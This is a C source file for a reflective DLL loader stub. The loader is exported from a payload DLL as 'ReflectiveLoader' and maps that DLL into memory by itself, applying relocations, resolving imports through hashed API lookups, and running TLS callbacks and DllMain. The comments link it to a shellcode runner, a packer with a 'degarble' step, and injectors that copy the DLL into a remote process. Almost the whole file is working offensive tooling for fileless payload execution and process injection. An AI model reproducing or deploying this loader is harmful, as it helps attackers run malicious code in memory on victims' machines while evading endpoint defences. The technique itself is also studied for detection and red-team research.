/*
 * rdlload.c — Reflective DLL loader stub (x86 and x64)
 *
 * Unlike peload.c (which is a *separate* stub prepended to a packed PE),
 * this stub is EMBEDDED INSIDE the DLL itself as an exported function called
 * "ReflectiveLoader". When the shellcode runner finds this export and calls
 * it, the DLL loads itself from wherever it currently sits in memory — no
 * external loader needed.
 *
 * The technique (Stephen Fewer / Dan Staples lineage):
 *
 *   1. Find our own base address by walking back from the current IP
 *   2. Parse our own PE headers in-place (we are raw DLL bytes in memory)
 *   3. Allocate a new region of the right size
 *   4. Copy headers + sections to the new region
 *   5. Apply base relocations
 *   6. Resolve our own import table
 *   7. Flush instruction cache
 *   8. Call DllMain(DLL_PROCESS_ATTACH)
 *   9. Return our new base address (as HANDLE) to the caller
 *
 * Payload layout when used with the pe2shellcode packer:
 *
 *   The packer prepends a tiny trampoline stub that:
 *     a) Calls the payload header parser (degarble / decompress)
 *     b) Locates ReflectiveLoader by export hash in the loaded DLL bytes
 *     c) Jumps to it
 *
 *   Alternatively, inject the raw DLL bytes anywhere and call the offset
 *   of ReflectiveLoader directly — the sRDI model.
 *
 * Build (see stubs/build.sh):
 *   x64: x86_64-w64-mingw32-gcc -Os -nostdlib -fno-stack-protector \
 *            -fPIC -mno-sse -fno-asynchronous-unwind-tables -D_WIN64  \
 *            -shared -o rdlload.x64.o -c rdlload.c
 *   x86: i686-w64-mingw32-gcc   -Os -nostdlib -fno-stack-protector \
 *            -fPIC -fno-asynchronous-unwind-tables                   \
 *            -shared -o rdlload.x86.o -c rdlload.c
 */

#include "loader.h"

/* ── extra WinAPI we need beyond the base K32 set ───────────────────────── */
typedef void (WINAPI *fnFlushInstructionCache)(HANDLE, LPVOID, uptr);

#define HASH_FlushInstructionCache 0x534c0ab8u
#define HASH_GetCurrentProcess     0x51e2a0b4u

/* Export hash of our own reflective loader function — used by the trampoline
 * or injector to find us without an IAT. FNV1a("ReflectiveLoader") */
#define HASH_ReflectiveLoader      0x2b46af80u

/* ── self-location: find our own DLL base ────────────────────────────────
 *
 * We use a call-pop sequence to get the current instruction pointer, then
 * scan backwards through memory in PAGE_SIZE steps until we find the
 * MZ/PE signature — that is our load address.
 *
 * On x64 we use RIP-relative addressing; on x86 we use the classic
 * call/pop trick via inline asm.
 */

#define PAGE_SIZE 0x1000u

static __attribute__((noinline)) u8*
find_self_base(void)
{
    u8 *ip;

#ifdef _WIN64
    /* RIP-relative: load address of this instruction */
    __asm__ __volatile__("leaq (%%rip), %0" : "=r"(ip));
#else
    /* Classic x86 call/pop */
    __asm__ __volatile__(
        "call 1f\n"
        "1: pop %0\n"
        : "=r"(ip)
    );
#endif

    /* Align down to nearest page boundary */
    ip = (u8*)((uptr)ip & ~(uptr)(PAGE_SIZE - 1));

    /* Walk back looking for MZ then valid PE signature */
    while ((uptr)ip > PAGE_SIZE) {
        IMAGE_DOS_HEADER *dos = (IMAGE_DOS_HEADER*)ip;
        if (dos->e_magic == IMAGE_DOS_SIGNATURE) {
            if (dos->e_lfanew > 0 && dos->e_lfanew < 0x1000) {
                u32 *pesig = (u32*)(ip + dos->e_lfanew);
                if (*pesig == IMAGE_NT_SIGNATURE)
                    return ip;
            }
        }
        ip -= PAGE_SIZE;
    }
    return NULL;
}

/* ── locate our own ReflectiveLoader export offset ──────────────────────
 *
 * Used externally: an injector or trampoline calls find_loader_offset()
 * to get the RVA of ReflectiveLoader within the raw DLL bytes, so it can
 * call it after copying the DLL into a target process.
 */
static u32
find_loader_rva(u8 *base)
{
    IMAGE_DOS_HEADER *dos   = (IMAGE_DOS_HEADER*)base;
    IMAGE_NT_HEADERS64 *nt  = (IMAGE_NT_HEADERS64*)(base + dos->e_lfanew);

    IMAGE_DATA_DIRECTORY *expdd;
#ifdef _WIN64
    expdd = &nt->OptionalHeader.DataDirectory[0];
#else
    IMAGE_NT_HEADERS32 *nt32 = (IMAGE_NT_HEADERS32*)(base + dos->e_lfanew);
    expdd = &nt32->OptionalHeader.DataDirectory[0];
#endif

    if (!expdd->VirtualAddress) return 0;

    IMAGE_EXPORT_DIRECTORY *exp =
        (IMAGE_EXPORT_DIRECTORY*)(base + expdd->VirtualAddress);

    u32 *names   = (u32*)(base + exp->AddressOfNames);
    u16 *ords    = (u16*)(base + exp->AddressOfNameOrdinals);
    u32 *funcs   = (u32*)(base + exp->AddressOfFunctions);

    for (u32 i = 0; i < exp->NumberOfNames; i++) {
        const char *name = (const char*)(base + names[i]);
        if (hash_name(name) == HASH_ReflectiveLoader)
            return funcs[ords[i]];
    }
    return 0;
}

/* ── section helpers ──────────────────────────────────────────────────── */

static u32 section_protect(u32 chars)
{
    if (chars & IMAGE_SCN_MEM_EXECUTE) {
        if (chars & IMAGE_SCN_MEM_WRITE)  return PAGE_EXECUTE_READWRITE;
        if (chars & IMAGE_SCN_MEM_READ)   return PAGE_EXECUTE_READ;
        return PAGE_EXECUTE;
    }
    if (chars & IMAGE_SCN_MEM_WRITE) return PAGE_READWRITE;
    return PAGE_READONLY;
}

/* ── the reflective loader itself ────────────────────────────────────────
 *
 * This is the function exported as "ReflectiveLoader".
 * Calling convention: __stdcall on x86 (matches DllMain), ms_abi on x64.
 * Returns: new base address as HANDLE (cast to uptr), or NULL on failure.
 *
 * The caller (injector / trampoline) only needs to:
 *   1. Copy raw DLL bytes somewhere executable
 *   2. Call base + RVA_of_ReflectiveLoader()
 *
 * No other setup required.
 */
__attribute__((section(".text.entry")))
HANDLE WINAPI ReflectiveLoader(void)
{
    /* ── step 1: resolve APIs from kernel32 ── */
    K32 k;
    resolve_k32(&k);

    /* Also need FlushInstructionCache and GetCurrentProcess */
    u8 *k32base = get_kernel32();
    fnFlushInstructionCache FlushIC =
        (fnFlushInstructionCache)resolve_export(k32base, HASH_FlushInstructionCache);
    typedef HANDLE (WINAPI *fnGetCurrentProcess)(void);
    fnGetCurrentProcess GetCurrentProcess =
        (fnGetCurrentProcess)resolve_export(k32base, HASH_GetCurrentProcess);

    /* ── step 2: find our own base in memory ── */
    u8 *src = find_self_base();
    if (!src) return NULL;

    IMAGE_DOS_HEADER *dos = (IMAGE_DOS_HEADER*)src;

    /* ── step 3: read NT headers (handle both 32/64) ── */
    uptr image_base;
    u32  image_size;
    u16  num_sections;
    u32  headers_size;
    u32  nt_offset    = dos->e_lfanew;

#ifdef _WIN64
    IMAGE_NT_HEADERS64 *nt = (IMAGE_NT_HEADERS64*)(src + nt_offset);
    image_base    = (uptr)nt->OptionalHeader.ImageBase;
    image_size    = nt->OptionalHeader.SizeOfImage;
    headers_size  = nt->OptionalHeader.SizeOfHeaders;
    num_sections  = nt->FileHeader.NumberOfSections;
#else
    IMAGE_NT_HEADERS32 *nt = (IMAGE_NT_HEADERS32*)(src + nt_offset);
    image_base    = (uptr)nt->OptionalHeader.ImageBase;
    image_size    = nt->OptionalHeader.SizeOfImage;
    headers_size  = nt->OptionalHeader.SizeOfHeaders;
    num_sections  = nt->FileHeader.NumberOfSections;
#endif

    /* ── step 4: allocate destination ── */
    u8 *mem = (u8*)k.VirtualAlloc(
        (LPVOID)image_base, image_size,
        MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE);

    if (!mem)
        mem = (u8*)k.VirtualAlloc(
            NULL, image_size,
            MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE);

    if (!mem) return NULL;

    uptr delta = (uptr)mem - image_base;

    /* ── step 5: copy headers ── */
    mem_copy(mem, src, headers_size);

    /* ── step 6: copy sections ── */
    IMAGE_SECTION_HEADER *sec;
#ifdef _WIN64
    sec = (IMAGE_SECTION_HEADER*)((u8*)(nt + 1));
#else
    sec = (IMAGE_SECTION_HEADER*)((u8*)(nt + 1));
#endif

    for (u16 i = 0; i < num_sections; i++) {
        if (!sec[i].SizeOfRawData) {
            /* BSS — zero it */
            if (sec[i].VirtualSize)
                mem_zero(mem + sec[i].VirtualAddress, sec[i].VirtualSize);
            continue;
        }
        mem_copy(mem + sec[i].VirtualAddress,
                 src + sec[i].PointerToRawData,
                 sec[i].SizeOfRawData);
        /* zero any extra virtual space (SizeOfRawData < VirtualSize) */
        if (sec[i].VirtualSize > sec[i].SizeOfRawData)
            mem_zero(mem + sec[i].VirtualAddress + sec[i].SizeOfRawData,
                     sec[i].VirtualSize - sec[i].SizeOfRawData);
    }

    /* ── step 7: base relocations ── */
    if (delta) {
        IMAGE_DATA_DIRECTORY *reloc_dd;
#ifdef _WIN64
        reloc_dd = &nt->OptionalHeader.DataDirectory[5];
#else
        reloc_dd = &nt->OptionalHeader.DataDirectory[5];
#endif
        if (reloc_dd->VirtualAddress) {
            IMAGE_BASE_RELOCATION *blk =
                (IMAGE_BASE_RELOCATION*)(mem + reloc_dd->VirtualAddress);
            u32 reloc_end = reloc_dd->VirtualAddress + reloc_dd->Size;

            while ((u8*)blk < mem + reloc_end && blk->SizeOfBlock) {
                u32  count   = (blk->SizeOfBlock - 8) / 2;
                u16 *entries = (u16*)((u8*)blk + 8);

                for (u32 j = 0; j < count; j++) {
                    u16 type   = entries[j] >> 12;
                    u16 offset = entries[j] & 0x0FFF;
                    u8 *target = mem + blk->VirtualAddress + offset;

#ifdef _WIN64
                    if (type == 10) /* IMAGE_REL_BASED_DIR64 */
                        *(u64*)target += delta;
#else
                    if (type == 3)  /* IMAGE_REL_BASED_HIGHLOW */
                        *(u32*)target += (u32)delta;
#endif
                }
                blk = (IMAGE_BASE_RELOCATION*)((u8*)blk + blk->SizeOfBlock);
            }
        }
    }

    /* ── step 8: resolve imports ── */
    IMAGE_DATA_DIRECTORY *imp_dd;
#ifdef _WIN64
    imp_dd = &nt->OptionalHeader.DataDirectory[1];
#else
    imp_dd = &nt->OptionalHeader.DataDirectory[1];
#endif

    if (imp_dd->VirtualAddress) {
        IMAGE_IMPORT_DESCRIPTOR *imp =
            (IMAGE_IMPORT_DESCRIPTOR*)(mem + imp_dd->VirtualAddress);

        while (imp->Name) {
            const char *dll_name = (const char*)(mem + imp->Name);
            HANDLE dll = k.LoadLibraryA(dll_name);

            uptr *thunk_ref = (uptr*)(mem + (imp->OriginalFirstThunk
                                             ? imp->OriginalFirstThunk
                                             : imp->FirstThunk));
            uptr *func_ptr  = (uptr*)(mem + imp->FirstThunk);

            while (*thunk_ref) {
#ifdef _WIN64
                if (*thunk_ref & (u64)1 << 63) {
                    /* import by ordinal */
                    *func_ptr = (uptr)k.GetProcAddress(
                        dll, (const char*)(uptr)(*thunk_ref & 0xFFFF));
                } else {
                    const char *name =
                        (const char*)(mem + *thunk_ref + 2); /* +2 skip hint */
                    *func_ptr = (uptr)k.GetProcAddress(dll, name);
                }
#else
                if (*thunk_ref & 0x80000000u) {
                    *func_ptr = (uptr)k.GetProcAddress(
                        dll, (const char*)(uptr)(*thunk_ref & 0xFFFF));
                } else {
                    const char *name =
                        (const char*)(mem + *thunk_ref + 2);
                    *func_ptr = (uptr)k.GetProcAddress(dll, name);
                }
#endif
                thunk_ref++;
                func_ptr++;
            }
            imp++;
        }
    }

    /* ── step 9: set section permissions ── */
    for (u16 i = 0; i < num_sections; i++) {
        if (!sec[i].VirtualSize) continue;
        DWORD old;
        k.VirtualProtect(
            mem + sec[i].VirtualAddress,
            sec[i].VirtualSize,
            section_protect(sec[i].Characteristics),
            &old);
    }

    /* ── step 10: flush instruction cache ── */
    if (FlushIC && GetCurrentProcess)
        FlushIC(GetCurrentProcess(), mem, image_size);

    /* ── step 11: TLS callbacks ── */
    IMAGE_DATA_DIRECTORY *tls_dd;
#ifdef _WIN64
    tls_dd = &nt->OptionalHeader.DataDirectory[9];
#else
    tls_dd = &nt->OptionalHeader.DataDirectory[9];
#endif

    if (tls_dd->VirtualAddress) {
#ifdef _WIN64
        IMAGE_TLS_DIRECTORY64 *tls =
            (IMAGE_TLS_DIRECTORY64*)(mem + tls_dd->VirtualAddress);
        u64 *cb = (u64*)tls->AddressOfCallBacks;
#else
        IMAGE_TLS_DIRECTORY32 *tls =
            (IMAGE_TLS_DIRECTORY32*)(mem + tls_dd->VirtualAddress);
        u32 *cb = (u32*)tls->AddressOfCallBacks;
#endif
        if (cb) {
            while (*cb) {
                ((DLL_ENTRY)(uptr)*cb)(
                    (HANDLE)mem, DLL_PROCESS_ATTACH, NULL);
                cb++;
            }
        }
    }

    /* ── step 12: call DllMain ── */
#ifdef _WIN64
    uptr ep_rva = nt->OptionalHeader.AddressOfEntryPoint;
#else
    uptr ep_rva = nt->OptionalHeader.AddressOfEntryPoint;
#endif
    if (ep_rva)
        ((DLL_ENTRY)(mem + ep_rva))((HANDLE)mem, DLL_PROCESS_ATTACH, NULL);

    /* return new base as HANDLE — caller can use this as a pseudo-HMODULE */
    return (HANDLE)mem;
}

/*
 * GetReflectiveLoaderOffset — helper exported for injectors.
 *
 * Returns the byte offset of ReflectiveLoader within the raw DLL image
 * pointed to by `dll_base`. An injector copies the DLL bytes to a remote
 * process, then adds this offset to get the callable address.
 *
 * Example (local):
 *   u8  *dll  = map_file("payload.dll");
 *   u32  off  = GetReflectiveLoaderOffset(dll);
 *   HANDLE h  = ((HANDLE(WINAPI*)(void))(dll + off))();
 */
__attribute__((section(".text")))
u32 WINAPI GetReflectiveLoaderOffset(u8 *dll_base)
{
    return find_loader_rva(dll_base);
}
